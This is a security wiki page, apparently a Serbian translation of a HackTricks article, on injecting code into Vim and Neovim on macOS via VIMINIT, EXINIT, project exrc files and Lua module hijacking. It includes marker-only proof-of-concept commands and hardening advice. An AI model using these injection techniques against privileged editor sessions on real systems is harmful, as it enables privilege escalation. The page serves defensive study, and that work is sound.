# <span class="translation-source-anchor" id="macos-vimneovim-applications-injection"></span>Ubrizgavanje u Vim/Neovim aplikacije na macOS-u

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Pregled

Vimov sopstveni skriptni jezik (Vimscript) može da pokrene **proizvoljne Ex komande i komande ljuske pri pokretanju** iz promenljivih okruženja. Ako privilegovaniji proces (tok održavanja/administratorski tok, `sudo vim …`, uređivač koji pokreće drugi alat, `crontab -e`, `visudo`, `git`/`less` koji poziva uređivač, …) pokrene Vim/Neovim sa okruženjem na koje napadač može da utiče, napadač dobija mogućnost izvršavanja koda u tom kontekstu.

## `VIMINIT`

Tokom inicijalizacije Vim čita i izvršava Ex komande iz **`VIMINIT`**. Ex komande obuhvataju `:!cmd` (pokreće komandu ljuske) i `:call system(...)`, pa jedna promenljiva omogućava proizvoljno izvršavanje pre uređivanja bilo koje datoteke.<sup>[[1]](#references)</sup>

```bash
echo "hi" > /tmp/victim.txt

# Shell command via Ex ':!'
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
ls -la /tmp/vim-executed

# Pure Vimscript: write the marker and exit without reading stdin
VIMINIT='call writefile(["x"], "/tmp/vim-vimscript")|qall!' vim /tmp/victim.txt
```

Komanda `:qa!`, prosleđena preko standardnog ulaza u prvom primeru, samo zatvara uređivač nakon izvršavanja sadržaja napada; u stvarnom scenariju žrtva može normalno da otvori Vim.

`VIMINIT` se tumači kao **jedna Ex linija komande**. Razdvojite niz komandi znakom `|` (ili doslovnim novim redom). Ova promenljiva ima prednost nad korisničkim vimrc-om i `EXINIT`, pa sadržaju napada nije potrebna zlonamerna konfiguraciona datoteka i izvršava se pre uobičajene korisničke konfiguracije.<sup>[[1]](#references)[[2]](#references)</sup>

## `EXINIT`

Ako `VIMINIT` nije postavljen, Vim (i kompatibilni programi `vi`/`ex`) koristi rezervnu opciju **`EXINIT`**, koja se izvršava na isti način. To je klasična varijanta iste mogućnosti iz doba programa vi.<sup>[[1]](#references)</sup>

```bash
printf ':qa!\n' | EXINIT='silent! !touch /tmp/exinit-executed' vim /tmp/victim.txt
ls -la /tmp/exinit-executed
```

## <span class="translation-source-anchor" id="project-local-rc-with-vim-exrc"></span>Lokalna projektna rc datoteka pomoću Vim opcije `exrc`

Ovo je alternativa za `VIMINIT` zasnovana na datoteci. Ako je žrtva u svojoj korisničkoj konfiguraciji uključila `set exrc`, Vim učitava i `.vimrc` (zatim `_vimrc` ili `.exrc`) iz **radnog direktorijuma**, a ne samo iz direktorijuma datoteke koja se uređuje. Postavite lokalnu projektnu datoteku `.vimrc` i navedite žrtvu da pokrene Vim iz tog projekta. Na Unixu Vim primenjuje ograničenja `secure` na lokalnu rc datoteku čiji je vlasnik neko drugi, ali arhiva koju žrtva raspakuje obično daje postavljenoj datoteci vlasništvo žrtve i zaobilazi tu proveru.<sup>[[1]](#references)</sup>

Ovaj izolovani marker prikazuje okidač pri pokretanju bez menjanja stvarne korisničke konfiguracije:<sup>[[1]](#references)</sup>

```bash
lab=$(mktemp -d)
mkdir -p "$lab/home" "$lab/project"
printf 'set exrc\n' > "$lab/home/.vimrc"
printf 'call writefile(["loaded"], "%s/hit")\n' "$lab" > "$lab/project/.vimrc"
(cd "$lab/project" && env -u VIMINIT -u EXINIT HOME="$lab/home" vim -c 'qa!' >/dev/null 2>&1)
test -e "$lab/hit" && echo 'project rc loaded'
rm -r "$lab"
```

Neovim se razlikuje: aktuelne verzije zahtevaju da se pre izvršavanja ukaže poverenje lokalnim projektnim datotekama `.nvim.lua`, `.nvimrc` ili `.exrc`. Poverenje se određuje na osnovu kontrolne sume sadržaja datoteke, pa je za izmenu već pouzdane datoteke potrebno ponovo potvrditi poverenje. Napadač koji može samo da postavi datoteku u repozitorijum ne može da računa na neprimetno izvršavanje preko `exrc`; razlikujte ovaj put, koji zahteva izričit pristanak i poverenje, od puta preko Lua `require()` iz trenutnog direktorijuma, opisanog u nastavku.<sup>[[4]](#references)[[5]](#references)</sup>

Za upisivu **korisničku** vimrc datoteku umesto one lokalne za projekat, pogledajte [konfiguraciju pokretanja Vima na macOS-u](../../macos-auto-start-locations.md#vim-startup-configuration).

## <span class="translation-source-anchor" id="startup-suppression-and-exploitability"></span>Onemogućavanje inicijalizacije pri pokretanju i mogućnost iskorišćavanja

Ova mogućnost zavisi od **uobičajenog pokretanja**. `vim -u NONE` / `nvim -u NONE` preskaču inicijalizaciju iz okruženja i korisničke konfiguracije (kao i dodatke), dok `-u <file>` umesto toga koristi tu datoteku. Vim opcije `-es`/`-Es` i Neovim opcije `-es`, `-Es` ili `-l` takođe preskaču ove korake inicijalizacije. Nemojte smatrati da je `--headless` bezbedan režim: uobičajeno pokretanje Neovima bez grafičkog interfejsa i dalje obrađuje `VIMINIT`.<sup>[[1]](#references)[[2]](#references)</sup>

Zato proverite ceo lanac pokretanja: promenljiva mora da prođe kroz omotač, pravila za `sudo`, pokretač poslova i izbor uređivača, a završna komanda ne sme da forsira `-u NONE`/`NORC` ili paketni režim. Pouzdan sadržaj napada može da se završi komandom `|qall!`, što takođe olakšava testiranje omotača koji ne obezbeđuju TTY.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="neovim-current-directory-lua-module-hijacking"></span>Otmica Lua modula u trenutnom direktorijumu u Neovimu

Посебна Neovim примитива за убацивање кода утиче на верзије чији Lua `package.path`/`package.cpath` и даље садрже шаблоне за тренутни директоријум као што су `./?.lua` или `./?.so`. Само покретање Neovim-а није довољно: конфигурација или додатак морају да позову `require("name")`, а ниједан ранији учитавач не сме да разреши то име. Чест окидач је **провера опционе зависности** , попут `pcall(require, "optional_dep")`; ако се датотека `optional_dep.lua` постави у радни директоријум под контролом нападача, она се извршава без укључивања засебне функције локалне конфигурације `'exrc'`. Основне модуле `vim.*` и модуле који су већ пронађени на `'runtimepath'` обично није могуће засенити, зато попишите стварне недостајуће/опционе позиве `require()` уместо да нагађате имена.<sup>[[3]](#references)</sup>

Следећи пример репродукује примитиву учитавача помоћу безопасног маркера:<sup>[[3]](#references)</sup>

```bash
mkdir -p /tmp/nvim-cwd-hijack
cat > /tmp/nvim-cwd-hijack/optional_dep.lua <<'LUA'
vim.fn.writefile({"loaded"}, "/tmp/nvim-cwd-hit")
return {}
LUA

cd /tmp/nvim-cwd-hijack
nvim --clean --headless '+lua require("optional_dep")' +qa
cat /tmp/nvim-cwd-hit
```

Проверите покренуту верзију уместо да се ослањате само на број верзије:<sup>[[3]](#references)</sup>

```bash
nvim --clean --headless '+lua io.write(package.path)' +qa 2>&1 | tr ';' '\n'
```

Узводни пројекат прати уклањање резервног пута до тренутног директоријума при уобичајеном покретању уређивача, уз задржавање понашања Lua скрипти (`nvim -l`). Док инсталирана верзија не престане да га излаже, поставите ово на **почетак** датотеке `init.lua` (намерно уклања релативне шаблоне Lua/C модула за тренутни директоријум, па га немојте примењивати у радним токовима којима су потребни):<sup>[[3]](#references)</sup>

```lua
local function drop_cwd(path)
  local keep = {}
  for entry in path:gmatch("[^;]+") do
    if not entry:match("^%./") then keep[#keep + 1] = entry end
  end
  return table.concat(keep, ";")
end
package.path = drop_cwd(package.path)
package.cpath = drop_cwd(package.cpath)
```

## <span class="translation-source-anchor" id="notes-and-caveats"></span>Напомене и ограничења

- **Neovim** узима у обзир и `VIMINIT` и резервни `EXINIT`, али је његова уобичајена корисничка конфигурација `init.vim` или `init.lua`.<sup>[[2]](#references)</sup>
- Путања преко променљиве окружења не захтева датотеку у коју може да се уписује. Отимање локалних rc датотека и модула из тренутног директоријума засебне су примитиве које захтевају датотеке.<sup>[[1]](#references)[[3]](#references)</sup>
- Локалне rc датотеке пројекта разликују се од моделинија и од горе описаног резервног пута за `require()` до тренутног директоријума. Vim и Neovim имају различите провере за њих; погледајте горе описани ток рада са пројектним `exrc`.<sup>[[1]](#references)[[4]](#references)</sup>
- Променљиве за избор уређивача само одређују који ће се програм покренути; оне не гарантују да ће `VIMINIT` стићи до коначног процеса. Проверите тачно окружење и аргументе на граници извршавања Vim-а/Neovim-а.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="hardening"></span>Ojačavanje bezbednosti

- Изричито уклоните променљиве пре покретања уређивача са привилегијама или у аутоматизованом окружењу: `env -u VIMINIT -u EXINIT /usr/bin/vim -u NONE -- "$file"`. Опција `-u NONE` је важна када позивалац мора да занемари све корисничке изворе при покретању.<sup>[[1]](#references)[[2]](#references)</sup>
- Подесите `EDITOR`/`VISUAL` на поуздане апсолутне путање, избегавајте покретање интерактивних уређивача као root са наслеђеним корисничким окружењем и осигурајте да омотачи не могу поново да поставе `VIMINIT`/`EXINIT` након чишћења окружења.<sup>[[1]](#references)[[2]](#references)</sup>
- За Neovim, ажурирајте на верзију која уклања Lua/C шаблоне за претрагу тренутног директоријума у режиму уређивача или их уклоните пре учитавања додатака. Проверите код додатака да ли садржи опционе позиве `pcall(require, ...)` при отварању непоузданих репозиторијума.<sup>[[3]](#references)</sup>
- Контролу над окружењем уређивача, радним директоријумом или конфигурацијом при покретању на циљном систему третирајте као потенцијалну примитиву за извршавање кода у безбедносном контексту уређивача.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Vim документација — `starting.txt` (покретање, иницијализација, `VIMINIT`, `EXINIT`)](https://vimhelp.org/starting.txt.html#initialization)
- [2] [Neovim документација — покретање и иницијализација](https://neovim.io/doc/user/starting/)
- [3] [Neovim проблем #38966 — резервни пут до тренутног директоријума у функцији `require()`](https://github.com/neovim/neovim/issues/38966)
- [4] [Neovim опције — пројектни `exrc` и захтев за поверење](https://neovim.io/doc/user/options/#%27exrc%27)
- [5] [Neovim уређивање — поуздане датотеке и `:trust`](https://neovim.io/doc/user/editing/#trust)
{{#include ../../../banners/hacktricks-training.md}}
